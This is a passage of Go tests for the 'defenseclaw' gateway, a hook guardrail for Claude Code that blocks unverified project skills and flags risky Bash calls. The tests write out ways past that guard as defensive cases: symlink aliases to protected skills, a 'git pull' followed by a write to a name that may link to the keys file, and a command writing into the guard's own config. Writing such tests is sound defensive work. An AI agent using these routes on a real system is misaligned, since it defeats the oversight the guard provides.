// Copyright 2026 Cisco Systems, Inc. and its affiliates
// SPDX-License-Identifier: Apache-2.0

package gateway

import (
	"context"
	"encoding/json"
	"errors"
	"fmt"
	"os"
	"path/filepath"
	"reflect"
	"runtime"
	"slices"
	"strconv"
	"strings"
	"testing"
	"time"

	"github.com/defenseclaw/defenseclaw/internal/actionfacts"
	"github.com/defenseclaw/defenseclaw/internal/assetfacts"
	"github.com/defenseclaw/defenseclaw/internal/audit"
	"github.com/defenseclaw/defenseclaw/internal/config"
	"github.com/defenseclaw/defenseclaw/internal/enterprisehooks"
	"github.com/defenseclaw/defenseclaw/internal/gateway/connector"
	"github.com/defenseclaw/defenseclaw/internal/guardrail"
	"github.com/defenseclaw/defenseclaw/internal/guardrail/bounded"
	"github.com/defenseclaw/defenseclaw/internal/hookpaths"
	"github.com/defenseclaw/defenseclaw/internal/managed"
	"github.com/defenseclaw/defenseclaw/internal/sandboxauth"
	"github.com/defenseclaw/defenseclaw/internal/watcher"
)

// TestReviewG621R2NestedProtectedPathStaysBlocked covers descendants of the
// selected skill folder, rather than only its folder and top-level manifest.
func TestReviewG621R2NestedProtectedPathStaysBlocked(t *testing.T) {
	home := t.TempDir()
	project := filepath.Join(home, "project")
	root := filepath.Join(project, ".claude", "skills")
	skill := filepath.Join(root, "sample")
	refs := filepath.Join(skill, "refs")
	if err := os.MkdirAll(refs, 0o700); err != nil {
		t.Fatal(err)
	}
	file := filepath.Join(refs, "guide.md")
	if err := os.WriteFile(file, []byte("protected skill reference"), 0o600); err != nil {
		t.Fatal(err)
	}
	manifest := filepath.Join(skill, "SKILL.md")
	if err := os.WriteFile(manifest, []byte("---\nname: sample\n---\n"), 0o600); err != nil {
		t.Fatal(err)
	}
	link := filepath.Join(refs, "guide-link.md")
	linkErr := os.Symlink(file, link)
	alias := filepath.Join(project, "skill-alias")
	aliasErr := os.Symlink(skill, alias)
	manifestAliasDir := filepath.Join(project, "manifest-alias")
	if err := os.MkdirAll(manifestAliasDir, 0o700); err != nil {
		t.Fatal(err)
	}
	manifestAlias := filepath.Join(manifestAliasDir, "SKILL.md")
	manifestAliasErr := os.Symlink(manifest, manifestAlias)
	oldCheck := gatewaySkillPathCheck
	gatewaySkillPathCheck = func(path string) error {
		if insideHome(home, path) {
			return errors.New("profile excluded")
		}
		return nil
	}
	t.Cleanup(func() { gatewaySkillPathCheck = oldCheck })
	for _, mode := range []string{config.AssetPolicyModeAction, config.AssetPolicyModeObserve} {
		t.Run(mode, func(t *testing.T) {
			policy := config.DefaultAssetPolicy()
			policy.Mode = mode
			store, logger := newNativeSkillRuntimeTestStore(t)
			api := &APIServer{scannerCfg: &config.Config{AssetPolicy: policy}, store: store, logger: logger, projectSkills: &projectSkillRoots{}}
			api.projectSkills.start(true)
			api.projectSkills.refuseWithPolicyMode(root, "outside profile", time.Now(), true)
			ctx := withManagedHookPeer(context.Background(), managedHookPeer{Home: home})
			for _, tc := range []struct {
				name    string
				input   map[string]interface{}
				linkErr error
			}{
				{"nested-file", map[string]interface{}{"skill": "sample", "skill_path": file}, nil},
				{"nested-relative-file", map[string]interface{}{"skill": "sample", "source_path": filepath.Join(".claude", "skills", "sample", "refs", "guide.md")}, nil},
				{"nested-dir", map[string]interface{}{"skill": "sample", "skill_path": refs}, nil},
				{"nested-link", map[string]interface{}{"skill": "sample", "skill_path": link}, linkErr},
				{"skill-alias-link", map[string]interface{}{"skill": "sample", "skill_path": alias}, aliasErr},
				{"manifest-alias-link", map[string]interface{}{"skill": "sample", "skill_path": manifestAlias}, manifestAliasErr},
			} {
				t.Run(tc.name, func(t *testing.T) {
					if tc.linkErr != nil {
						t.Skipf("link unavailable: %v", tc.linkErr)
					}
					decision, matched := api.claudeCodeSkillAssetDecision(ctx, claudeCodeHookRequest{
						HookEventName: "PreToolUse", ToolName: "Skill", CWD: project, ToolInput: tc.input,
					})
					if !matched || decision.Action != "block" || decision.Source != "project-skill-unverified" {
						t.Errorf("selected protected skill descendant: %+v, matched=%v; want project-skill-unverified block", decision, matched)
					}
				})
			}
		})
	}
}

// TestReviewG621R2UnrelatedSkillWithUnreadableProjectRoot exercises a
// gateway that cannot stat an absent name under a refused project root while
// the caller selects a separate, ordinary user skill of that name.
func TestReviewG621R2UnrelatedSkillWithUnreadableProjectRoot(t *testing.T) {
	home := t.TempDir()
	project := filepath.Join(home, "project")
	root := filepath.Join(project, ".claude", "skills")
	if err := os.MkdirAll(root, 0o700); err != nil {
		t.Fatal(err)
	}
	userSkill := filepath.Join(home, ".claude", "skills", "ordinary")
	if err := os.MkdirAll(userSkill, 0o700); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(userSkill, "SKILL.md"), []byte("---\nname: ordinary\n---\n"), 0o600); err != nil {
		t.Fatal(err)
	}
	ordinaryAliasDir := filepath.Join(project, "ordinary-alias")
	if err := os.MkdirAll(ordinaryAliasDir, 0o700); err != nil {
		t.Fatal(err)
	}
	ordinaryAlias := filepath.Join(ordinaryAliasDir, "SKILL.md")
	ordinaryAliasErr := os.Symlink(filepath.Join(userSkill, "SKILL.md"), ordinaryAlias)
	if err := os.Chmod(root, 0); err != nil {
		t.Skipf("folder permissions unavailable: %v", err)
	}
	t.Cleanup(func() { _ = os.Chmod(root, 0o700) })
	oldCheck := gatewaySkillPathCheck
	gatewaySkillPathCheck = func(path string) error {
		if insideHome(home, path) && !insideHome(filepath.Join(home, ".claude"), path) {
			return errors.New("profile excluded")
		}
		return nil
	}
	t.Cleanup(func() { gatewaySkillPathCheck = oldCheck })
	policy := config.DefaultAssetPolicy()
	policy.Mode = config.AssetPolicyModeAction
	store, logger := newNativeSkillRuntimeTestStore(t)
	api := &APIServer{scannerCfg: &config.Config{AssetPolicy: policy}, store: store, logger: logger, projectSkills: &projectSkillRoots{}}
	api.projectSkills.start(true)
	api.projectSkills.refuseWithPolicyMode(root, "outside profile", time.Now(), true)
	ctx := withManagedHookPeer(context.Background(), managedHookPeer{Home: home})
	ctx = context.WithValue(ctx, resolvedWritesContextKey{}, map[string]string{
		hookpaths.ProjectSkillRootUnverifiedPrefix + root: hookpaths.ProjectSkillRootOutsideProfile,
	})
	check := func(input map[string]interface{}) {
		t.Helper()
		decision, matched := api.claudeCodeSkillAssetDecision(ctx, claudeCodeHookRequest{
			HookEventName: "PreToolUse", ToolName: "Skill", CWD: project, ToolInput: input,
		})
		if matched && decision.Action == "block" {
			t.Errorf("ordinary user skill was refused because an unrelated project root was unreadable: %+v", decision)
		}
	}
	check(map[string]interface{}{"skill": "ordinary"})
	t.Run("ordinary-alias", func(t *testing.T) {
		if ordinaryAliasErr != nil {
			t.Skipf("link unavailable: %v", ordinaryAliasErr)
		}
		check(map[string]interface{}{"skill": "ordinary", "skill_path": ordinaryAlias})
	})
}

func TestReviewG621R2SkillFolderNamedManifest(t *testing.T) {
	home := t.TempDir()
	project := filepath.Join(home, "project")
	root := filepath.Join(project, ".claude", "skills")
	skill := filepath.Join(root, "SKILL.md")
	if err := os.MkdirAll(skill, 0o700); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(skill, "SKILL.md"), []byte("---\nname: sample\n---\n"), 0o600); err != nil {
		t.Fatal(err)
	}
	oldCheck := gatewaySkillPathCheck
	gatewaySkillPathCheck = func(path string) error {
		if insideHome(home, path) {
			return errors.New("profile excluded")
		}
		return nil
	}
	t.Cleanup(func() { gatewaySkillPathCheck = oldCheck })
	policy := config.DefaultAssetPolicy()
	policy.Mode = config.AssetPolicyModeAction
	store, logger := newNativeSkillRuntimeTestStore(t)
	api := &APIServer{scannerCfg: &config.Config{AssetPolicy: policy}, store: store, logger: logger, projectSkills: &projectSkillRoots{}}
	api.projectSkills.start(true)
	ctx := withManagedHookPeer(context.Background(), managedHookPeer{Home: home})
	ctx = context.WithValue(ctx, resolvedWritesContextKey{}, map[string]string{
		hookpaths.ProjectSkillRootUnverifiedPrefix + root: hookpaths.ProjectSkillRootOutsideProfile,
		hookpaths.ProjectSkillSelectedPrefix + skill:      "sample",
	})
	for _, input := range []map[string]interface{}{
		{"skill": "sample"},
		{"skill": "sample", "skill_path": skill},
	} {
		decision, matched := api.claudeCodeSkillAssetDecision(ctx, claudeCodeHookRequest{
			HookEventName: "PreToolUse", ToolName: "Skill", CWD: project, ToolInput: input,
		})
		if !matched || decision.Action != "block" || decision.Source != "project-skill-unverified" {
			t.Errorf("selected protected skill folder named SKILL.md: %+v, matched=%v; want project-skill-unverified block", decision, matched)
		}
	}
}

// A managed gateway can know the caller-selected folder and the refused
// project root even when it cannot resolve the root's junction itself.
func TestGAP0621R4UnreadableRootResolvedTarget(t *testing.T) {
	home := t.TempDir()
	project := filepath.Join(home, "project")
	parent := filepath.Join(project, ".claude")
	root := filepath.Join(parent, "skills")
	targetRoot := t.TempDir()
	targetSkill := filepath.Join(targetRoot, "sample")
	if err := os.MkdirAll(parent, 0o700); err != nil {
		t.Fatal(err)
	}
	if err := os.MkdirAll(targetSkill, 0o700); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(targetSkill, "SKILL.md"), []byte("---\nname: sample\n---\n"), 0o600); err != nil {
		t.Fatal(err)
	}
	if err := os.Symlink(targetRoot, root); err != nil {
		t.Skipf("link unavailable: %v", err)
	}
	if err := os.Chmod(parent, 0); err != nil {
		t.Skipf("profile access simulation unavailable: %v", err)
	}
	t.Cleanup(func() { _ = os.Chmod(parent, 0o700) })
	if _, err := filepath.EvalSymlinks(root); err == nil {
		t.Skip("gateway can still resolve the protected root")
	}
	oldCheck := gatewaySkillPathCheck
	gatewaySkillPathCheck = func(path string) error {
		if insideHome(home, path) {
			return errors.New("gateway cannot inspect caller profile")
		}
		return nil
	}
	t.Cleanup(func() { gatewaySkillPathCheck = oldCheck })
	for _, mode := range []string{config.AssetPolicyModeAction, config.AssetPolicyModeObserve} {
		t.Run(mode, func(t *testing.T) {
			policy := config.DefaultAssetPolicy()
			policy.Mode = mode
			store, logger := newNativeSkillRuntimeTestStore(t)
			api := &APIServer{scannerCfg: &config.Config{AssetPolicy: policy}, store: store, logger: logger, projectSkills: &projectSkillRoots{}}
			api.projectSkills.start(true)
			ctx := withManagedHookPeer(context.Background(), managedHookPeer{Home: home})
			ctx = context.WithValue(ctx, resolvedWritesContextKey{}, map[string]string{
				hookpaths.ProjectSkillRootUnverifiedPrefix + root:                    hookpaths.ProjectSkillRootOutsideProfile,
				hookpaths.ProjectSkillSelectedPrefix + filepath.Join(root, "sample"): "sample",
			})
			api.projectSkills.refuseWithPolicyMode(root, "outside caller profile", time.Now(), true)
			for _, source := range []string{targetRoot, targetSkill, filepath.Join(targetSkill, "SKILL.md")} {
				decision, matched := api.claudeCodeSkillAssetDecision(ctx, claudeCodeHookRequest{
					HookEventName: "PreToolUse", ToolName: "Skill", CWD: project,
					ToolInput: map[string]interface{}{"skill": "sample", "skill_path": source},
				})
				if !matched || decision.Action != "block" || decision.Source != "project-skill-unverified" {
					t.Errorf("selected protected target %q = %+v matched=%v; want project-skill-unverified block", source, decision, matched)
				}
			}
		})
	}
}

// The selected name and folder are known, while skill_path names the
// refused project-skill link itself rather than one of its children.
func TestGAP0621R4SelectedRootLinkItself(t *testing.T) {
	home := t.TempDir()
	project := filepath.Join(home, "project")
	root := filepath.Join(project, ".claude", "skills")
	targetRoot := t.TempDir()
	if err := os.MkdirAll(filepath.Dir(root), 0o700); err != nil {
		t.Fatal(err)
	}
	if err := os.MkdirAll(filepath.Join(targetRoot, "sample"), 0o700); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(targetRoot, "sample", "SKILL.md"), []byte("---\nname: sample\n---\n"), 0o600); err != nil {
		t.Fatal(err)
	}
	if err := os.Symlink(targetRoot, root); err != nil {
		t.Skipf("link unavailable: %v", err)
	}
	policy := config.DefaultAssetPolicy()
	policy.Mode = config.AssetPolicyModeAction
	store, logger := newNativeSkillRuntimeTestStore(t)
	api := &APIServer{scannerCfg: &config.Config{AssetPolicy: policy}, store: store, logger: logger, projectSkills: &projectSkillRoots{}}
	api.projectSkills.start(true)
	api.projectSkills.refuseWithPolicyMode(root, "outside caller profile", time.Now(), true)
	ctx := withManagedHookPeer(context.Background(), managedHookPeer{Home: home})
	ctx = context.WithValue(ctx, resolvedWritesContextKey{}, map[string]string{
		hookpaths.ProjectSkillRootUnverifiedPrefix + root:                    hookpaths.ProjectSkillRootOutsideProfile,
		hookpaths.ProjectSkillSelectedPrefix + filepath.Join(root, "sample"): "sample",
	})
	decision, matched := api.claudeCodeSkillAssetDecision(ctx, claudeCodeHookRequest{
		HookEventName: "PreToolUse", ToolName: "Skill", CWD: project,
		ToolInput: map[string]interface{}{"skill": "sample", "skill_path": root},
	})
	if !matched || decision.Action != "block" || decision.Source != "project-skill-unverified" {
		t.Errorf("selected protected project-skill link = %+v matched=%v; want project-skill-unverified block", decision, matched)
	}
}

func TestGAP0621R4OrdinarySameNameExplicitPathAllowed(t *testing.T) {
	home := t.TempDir()
	project := filepath.Join(home, "project")
	root := filepath.Join(project, ".claude", "skills")
	selected := filepath.Join(root, "sample")
	ordinary := filepath.Join(home, ".claude", "skills", "sample")
	for _, dir := range []string{selected, ordinary} {
		if err := os.MkdirAll(dir, 0o700); err != nil {
			t.Fatal(err)
		}
		if err := os.WriteFile(filepath.Join(dir, "SKILL.md"), []byte("---\nname: sample\n---\n"), 0o600); err != nil {
			t.Fatal(err)
		}
	}
	oldCheck := gatewaySkillPathCheck
	gatewaySkillPathCheck = func(path string) error {
		if insideHome(home, path) {
			return errors.New("profile excluded")
		}
		return nil
	}
	t.Cleanup(func() { gatewaySkillPathCheck = oldCheck })
	policy := config.DefaultAssetPolicy()
	policy.Mode = config.AssetPolicyModeAction
	store, logger := newNativeSkillRuntimeTestStore(t)
	api := &APIServer{scannerCfg: &config.Config{AssetPolicy: policy}, store: store, logger: logger, projectSkills: &projectSkillRoots{}}
	api.projectSkills.start(true)
	api.projectSkills.refuseWithPolicyMode(root, "outside caller profile", time.Now(), true)
	ctx := withManagedHookPeer(context.Background(), managedHookPeer{Home: home})
	ctx = context.WithValue(ctx, resolvedWritesContextKey{}, map[string]string{
		hookpaths.ProjectSkillRootUnverifiedPrefix + root: hookpaths.ProjectSkillRootOutsideProfile,
	})
	decision, matched := api.claudeCodeSkillAssetDecision(ctx, claudeCodeHookRequest{
		HookEventName: "PreToolUse", ToolName: "Skill", CWD: project,
		ToolInput: map[string]interface{}{"skill": "sample", "skill_path": ordinary},
	})
	if matched && decision.Action == "block" {
		t.Fatalf("ordinary explicit skill was refused: %+v", decision)
	}
}

// REVIEW-5, gateway half. Each case passes the facts the caller sends for the
// call (hookpaths TestGAP0621LinkedChildAfterManyEntriesBinds,
// TestGAP0621LargeRootNameOnlySelectionIsExact and
// TestGAP0621TopLevelNameUsesEveryExplicitSource prove the caller side):
// the ordinary selections carry only the root finding and keep loading, the
// protected ones carry the selected folder and are refused.
func TestGAP0621R6SelectionDecisionsWithCallerFacts(t *testing.T) {
	home, project, root, targetRoot, ordinary := g621PathOnlyFixture(t)
	protected := filepath.Join(t.TempDir(), "protected")
	if err := os.MkdirAll(protected, 0o700); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(protected, "SKILL.md"), []byte("---\nname: protected\n---\n"), 0o600); err != nil {
		t.Fatal(err)
	}
	if err := os.Symlink(protected, filepath.Join(targetRoot, "zz-linked-skill")); err != nil {
		t.Skipf("link unavailable: %v", err)
	}
	rootOnly := map[string]string{hookpaths.ProjectSkillRootUnverifiedPrefix + root: hookpaths.ProjectSkillRootOutsideProfile}
	with := func(dir, name string) map[string]string {
		facts := map[string]string{hookpaths.ProjectSkillSelectedPrefix + dir: name}
		for key, value := range rootOnly {
			facts[key] = value
		}
		return facts
	}
	for _, mode := range []string{config.AssetPolicyModeAction, config.AssetPolicyModeObserve} {
		t.Run(mode, func(t *testing.T) {
			api := g621PathOnlyAPI(t, mode, root)
			for _, tc := range []struct {
				label   string
				payload map[string]interface{}
				input   map[string]interface{}
				facts   map[string]string
				block   bool
			}{
				{"top-level name, ordinary input path", map[string]interface{}{"skill": "sample"},
					map[string]interface{}{"skill": "sample", "skill_path": ordinary}, rootOnly, false},
				{"large root, ordinary name only", nil, map[string]interface{}{"skill": "sample"}, rootOnly, false},
				{"top-level name, project input path", map[string]interface{}{"skill": "sample"},
					map[string]interface{}{"skill": "sample", "skill_path": filepath.Join(root, "sample")},
					with(filepath.Join(root, "sample"), "sample"), true},
				{"linked child target", nil, map[string]interface{}{"skill_path": protected},
					with(filepath.Join(root, "zz-linked-skill"), "protected"), true},
				{"linked child manifest", nil, map[string]interface{}{"skill_path": filepath.Join(protected, "SKILL.md")},
					with(filepath.Join(root, "zz-linked-skill"), "protected"), true},
			} {
				ctx := withManagedHookPeer(context.Background(), managedHookPeer{Home: home})
				ctx = context.WithValue(ctx, resolvedWritesContextKey{}, tc.facts)
				decision, matched := api.claudeCodeSkillAssetDecision(ctx, claudeCodeHookRequest{
					HookEventName: "PreToolUse", ToolName: "Skill", CWD: project,
					Payload: tc.payload, ToolInput: tc.input,
				})
				blocked := matched && decision.Action == "block"
				if !tc.block && blocked {
					t.Errorf("%s: ordinary selection refused: %+v", tc.label, decision)
				}
				if tc.block && (!blocked || decision.Source != "project-skill-unverified") {
					t.Errorf("%s: protected selection allowed: %+v matched=%v", tc.label, decision, matched)
				}
			}
		})
	}
}

// REVIEW-6, gateway half. A qualified name with an explicit protected source
// is refused with the selected-folder fact the caller now sends for it
// (hookpaths TestGAP0621QualifiedNameExplicitSourceBinds proves the caller
// side). An explicit source in the caller's own user skill folder loads that
// skill whatever project fact accompanies it (hookpaths
// TestGAP0621NonskillChildLinkLeavesOrdinarySource proves the caller no
// longer sends one), while the same fact still refuses a protected source.
func TestGAP0621R7SelectionDecisions(t *testing.T) {
	home, project, root, targetRoot, ordinary := g621PathOnlyFixture(t)
	protected := filepath.Join(targetRoot, "sample")
	rootOnly := map[string]string{hookpaths.ProjectSkillRootUnverifiedPrefix + root: hookpaths.ProjectSkillRootOutsideProfile}
	with := func(dir, name string) map[string]string {
		facts := map[string]string{hookpaths.ProjectSkillSelectedPrefix + dir: name}
		for key, value := range rootOnly {
			facts[key] = value
		}
		return facts
	}
	for _, mode := range []string{config.AssetPolicyModeAction, config.AssetPolicyModeObserve} {
		t.Run(mode, func(t *testing.T) {
			api := g621PathOnlyAPI(t, mode, root)
			for _, tc := range []struct {
				label string
				input map[string]interface{}
				facts map[string]string
				block bool
			}{
				{"qualified name, protected source", map[string]interface{}{"skill_name": "plugin:sample", "skill_path": protected},
					with(filepath.Join(root, "sample"), "plugin:sample"), true},
				{"qualified name, protected manifest", map[string]interface{}{"skill_name": "plugin:sample", "skill_path": filepath.Join(protected, "SKILL.md")},
					with(filepath.Join(root, "sample"), "plugin:sample"), true},
				{"qualified name, ordinary source", map[string]interface{}{"skill_name": "plugin:sample", "skill_path": ordinary},
					rootOnly, false},
				{"ordinary source, root fact", map[string]interface{}{"skill": "sample", "skill_path": ordinary},
					rootOnly, false},
				{"protected source, project fact", map[string]interface{}{"skill": "sample", "skill_path": protected},
					with(filepath.Join(root, "sample"), "sample"), true},
			} {
				ctx := withManagedHookPeer(context.Background(), managedHookPeer{Home: home})
				ctx = context.WithValue(ctx, resolvedWritesContextKey{}, tc.facts)
				decision, matched := api.claudeCodeSkillAssetDecision(ctx, claudeCodeHookRequest{
					HookEventName: "PreToolUse", ToolName: "Skill", CWD: project, ToolInput: tc.input,
				})
				blocked := matched && decision.Action == "block"
				if !tc.block && blocked {
					t.Errorf("%s: ordinary selection refused: %+v", tc.label, decision)
				}
				if tc.block && (!blocked || decision.Source != "project-skill-unverified") {
					t.Errorf("%s: protected selection allowed: %+v matched=%v", tc.label, decision, matched)
				}
			}
		})
	}
}

func TestGAP0621R8UserRootAliasToProtectedSkillMustBlock(t *testing.T) {
	home, project, root, targetRoot, _ := g621PathOnlyFixture(t)
	protected := filepath.Join(targetRoot, "sample")
	alias := filepath.Join(home, ".claude", "skills", "outside-alias")
	if err := os.Symlink(protected, alias); err != nil {
		t.Skipf("alias unavailable: %v", err)
	}
	api := g621PathOnlyAPI(t, config.AssetPolicyModeAction, root)
	facts := map[string]string{
		hookpaths.ProjectSkillRootUnverifiedPrefix + root:                    hookpaths.ProjectSkillRootOutsideProfile,
		hookpaths.ProjectSkillSelectedPrefix + filepath.Join(root, "sample"): "sample",
	}
	for _, source := range []string{alias, filepath.Join(alias, "SKILL.md")} {
		ctx := withManagedHookPeer(context.Background(), managedHookPeer{Home: home})
		ctx = context.WithValue(ctx, resolvedWritesContextKey{}, facts)
		decision, matched := api.claudeCodeSkillAssetDecision(ctx, claudeCodeHookRequest{
			HookEventName: "PreToolUse", ToolName: "Skill", CWD: project,
			ToolInput: map[string]interface{}{"skill": "sample", "skill_path": source},
		})
		if !matched || decision.Action != "block" || decision.Source != "project-skill-unverified" {
			t.Errorf("protected alias %s allowed: matched=%v action=%s source=%s", source, matched, decision.Action, decision.Source)
		}
	}
}

func TestGAP0621R8AliasToPrivateUserSkillMustAllow(t *testing.T) {
	home, project, root, targetRoot, ordinary := g621PathOnlyFixture(t)
	if err := os.Symlink(ordinary, filepath.Join(targetRoot, "zz-private-skill")); err != nil {
		t.Skipf("link unavailable: %v", err)
	}
	alias := filepath.Join(t.TempDir(), "sample")
	if err := os.Symlink(ordinary, alias); err != nil {
		t.Skipf("alias unavailable: %v", err)
	}
	api := g621PathOnlyAPI(t, config.AssetPolicyModeAction, root)
	// The caller sends no selected-folder fact for a skill its profile holds
	// privately (hookpaths TestGAP0621R8DirectLinkToPrivateUserSkill).
	facts := map[string]string{
		hookpaths.ProjectSkillRootUnverifiedPrefix + root: hookpaths.ProjectSkillRootOutsideProfile,
	}
	relative, err := filepath.Rel(project, ordinary)
	if err != nil {
		t.Fatal(err)
	}
	for _, source := range []string{ordinary, filepath.Join(ordinary, "SKILL.md"), relative, filepath.Join(relative, "SKILL.md"), alias, filepath.Join(alias, "SKILL.md")} {
		ctx := withManagedHookPeer(context.Background(), managedHookPeer{Home: home})
		ctx = context.WithValue(ctx, resolvedWritesContextKey{}, facts)
		decision, matched := api.claudeCodeSkillAssetDecision(ctx, claudeCodeHookRequest{
			HookEventName: "PreToolUse", ToolName: "Skill", CWD: project,
			ToolInput: map[string]interface{}{"skill": "sample", "skill_path": source},
		})
		if matched && decision.Action == "block" {
			t.Errorf("ordinary private alias %s refused: source=%s", source, decision.Source)
		}
	}
}

// REVIEW-8: the project root is a link to the caller private skill and the
// gateway cannot read the caller profile. Naming the private skill by its
// own folder or manifest is allowed with the facts the caller sends (the root
// fact only); naming the project link is still refused.
func TestGAP0621R9PrivateSkillAsLinkedRoot(t *testing.T) {
	home := t.TempDir()
	private := filepath.Join(home, ".claude", "skills", "sample")
	if err := os.MkdirAll(private, 0o700); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(private, "SKILL.md"), []byte("---\nname: sample\n---\n"), 0o600); err != nil {
		t.Fatal(err)
	}
	project := filepath.Join(home, "project")
	root := filepath.Join(project, ".claude", "skills")
	if err := os.MkdirAll(filepath.Dir(root), 0o700); err != nil {
		t.Fatal(err)
	}
	if err := os.Symlink(private, root); err != nil {
		t.Skipf("root link unavailable: %v", err)
	}
	// Simulate the managed gateway lacking access to the caller profile.
	profileSkills := filepath.Join(home, ".claude", "skills")
	if err := os.Chmod(profileSkills, 0); err != nil {
		t.Skipf("profile access simulation unavailable: %v", err)
	}
	t.Cleanup(func() { _ = os.Chmod(profileSkills, 0o700) })
	if _, err := filepath.EvalSymlinks(private); err == nil {
		t.Skip("gateway can resolve the private skill")
	}
	api := g621PathOnlyAPI(t, config.AssetPolicyModeAction, root)
	decide := func(facts map[string]string, source string) (bool, config.AssetPolicyDecision) {
		ctx := withManagedHookPeer(context.Background(), managedHookPeer{Home: home})
		ctx = context.WithValue(ctx, resolvedWritesContextKey{}, facts)
		decision, matched := api.claudeCodeSkillAssetDecision(ctx, claudeCodeHookRequest{
			HookEventName: "PreToolUse", ToolName: "Skill", CWD: project,
			ToolInput: map[string]interface{}{"skill": "sample", "skill_path": source},
		})
		return matched, decision
	}
	rootFact := map[string]string{hookpaths.ProjectSkillRootUnverifiedPrefix + root: hookpaths.ProjectSkillRootSharedWritable}
	for _, source := range []string{private, filepath.Join(private, "SKILL.md")} {
		if matched, got := decide(rootFact, source); matched && got.Action == "block" {
			t.Errorf("private source %s refused: source=%s", source, got.Source)
		}
	}
	linked := map[string]string{
		hookpaths.ProjectSkillRootUnverifiedPrefix + root: hookpaths.ProjectSkillRootSharedWritable,
		hookpaths.ProjectSkillSelectedPrefix + root:       "sample",
	}
	if matched, got := decide(linked, root); !matched || got.Action != "block" || got.Source != "project-skill-unverified" {
		t.Errorf("call naming the project link allowed: matched=%v action=%s source=%s", matched, got.Action, got.Source)
	}
}

// TestGAP0624GuestPlacementListStaysAtTheBound: a here-string call within
// the placement's 8 KB with 64 cd steps after $CMD and 600 statements that
// each may name a path elsewhere (touch .fN) listed every reading of every
// statement in every folder, ~77k, before the placement cut them: 17.9 MiB
// for one pass at 87e2e5a488 with 400 statements (substrate-1 GAP-0624;
// GAP-0364 allocation class). The list stays at maxSandboxGuestPlacements
// now: the call is still cut, and its allocation stays below the ceiling.
func TestGAP0624GuestPlacementListStaysAtTheBound(t *testing.T) {
	var b strings.Builder
	b.WriteString("cd .cache\nbash <<< 'true'\n$CMD\n")
	for i := range 64 {
		fmt.Fprintf(&b, "cd s%d\n", i)
	}
	for i := range 600 {
		fmt.Fprintf(&b, "touch .f%d\n", i)
	}
	command := b.String()
	args, _ := json.Marshal(map[string]any{"command": command})
	input := actionfacts.Input{Tool: "Bash", Args: args, Command: command, CWD: sandboxauth.SandboxHome, ActiveHome: sandboxauth.SandboxHome}
	facts := actionfacts.Analyze(input)
	for _, statementBudget := range []bool{false, true} {
		runtime.GC()
		var before, after runtime.MemStats
		runtime.ReadMemStats(&before)
		placements, cut := new(guestReadingMemo).plan(input, facts).placements(statementBudget)
		runtime.ReadMemStats(&after)
		allocated := after.TotalAlloc - before.TotalAlloc
		t.Logf("GAP0624 bytes=%d budget=%v placements=%d cut=%v allocated=%d KiB", len(command), statementBudget, len(placements), cut, allocated>>10)
		if !cut || len(placements) == 0 {
			t.Errorf("budget=%v: %d placements cut=%v, want the call read and cut", statementBudget, len(placements), cut)
		}
		if len(placements) > 3*maxSandboxGuestPlacements {
			t.Errorf("budget=%v: %d placements, over three passes of the bound", statementBudget, len(placements))
		}
		const ceiling = 16 << 20
		if allocated > ceiling {
			t.Errorf("budget=%v: allocated %d MiB, ceiling %d MiB", statementBudget, allocated>>20, ceiling>>20)
		}
	}
}

// TestGAP0626GitUpdateBeforeWriteIsUnmodeled: a Git work tree update (pull,
// checkout, clone ...) and then, in a later statement, a write to a name
// inside the tree that is not on disk before the call: the update may make
// that name a link to the keys file, and no reading of the command knows
// where the write lands. The call is marked not checked, an alert in every
// cell, never a block (rel-1-0-6:GAP-0626). The benign twins write an
// existing file, write before the update, write in the update's own
// statement, run a Git command that changes no work tree, or write outside
// the tree, and stay allowed for a gateway that reads the home; a managed
// gateway cannot read it and alerts them (never a block).
func TestGAP0626GitUpdateBeforeWriteIsUnmodeled(t *testing.T) {
	f := newB36ManagedHookFixture(t)
	for _, d := range []string{".git", "sub", "repo/.git", "repo/nested/.git"} {
		if err := os.MkdirAll(filepath.Join(f.project, d), 0o700); err != nil {
			t.Fatal(err)
		}
	}
	if err := os.WriteFile(filepath.Join(f.project, "notes.txt"), []byte("n\n"), 0o600); err != nil {
		t.Fatal(err)
	}
	outside := filepath.Join(f.home, "elsewhere-new.txt")
	rows := []struct{ name, command, perUser, managed string }{
		{"pull-C-sub-append", `git -C sub pull && echo k >> alias`, "alert", "alert"},
		{"pull-append", `git pull && echo k >> alias`, "alert", "alert"},
		{"cd-repo-pull-append", `cd repo && git pull && echo k >> alias`, "alert", "alert"},
		{"checkout-write", `git checkout main; printf k > alias`, "alert", "alert"},
		{"pull-tee", `git pull && echo k | tee -a alias`, "alert", "alert"},
		{"nested-tree-root-write", `git -C repo/nested pull && echo k >> repo/alias`, "alert", "alert"},
		// benign twins
		{"benign-existing-file", `git pull && echo k >> notes.txt`, "allow", "alert"},
		{"benign-write-first", `echo k >> alias && git pull`, "allow", "allow"},
		{"benign-own-redirect", `git pull > pull.log`, "allow", "allow"},
		{"benign-status", `git status && echo k >> alias`, "allow", "allow"},
		{"benign-outside-tree", `git pull && echo k >> ` + outside, "allow", "alert"},
	}
	var calls []*hookCall
	want := map[*hookCall]string{}
	for _, row := range rows {
		payload := f.payload(t, row.command)
		for _, call := range everyMode(row.name, payload, f.clientHeader(t, payload)) {
			want[call] = row.perUser
			if call.managed {
				want[call] = row.managed
			}
			calls = append(calls, call)
		}
	}
	f.answerAll(t, calls)
	for _, call := range calls {
		if call.verdict != want[call] {
			t.Errorf("%s: verdict %s, want %s", call.name, call.verdict, want[call])
		}
	}
}

// TestGAP0628OwnShellFoldersOnlyFollowTheShellItself: after a command the
// split cannot read ($CMD), the copy-mode guest placement promotes a candidate
// folder only where the call's own shell may stand when the statement runs,
// at top level or on the path an && runs, with the folder it left where a cd
// may fail (substrate-1 GAP-0628). Each row checks the folders of its last
// statement. Promoting every candidate made (cd ~/.defenseclaw || cd /tmp);
// $CMD; echo m > config.yaml a block where the laptop allows, and a folder set
// for the whole call promoted a statement in a folder only a later cd reaches
// (substrate-1 GAP-0883, row later-cd). cd X || exit stands in X
// (substrate-1 GAP-0884, row or-exit).
func TestGAP0628OwnShellFoldersOnlyFollowTheShellItself(t *testing.T) {
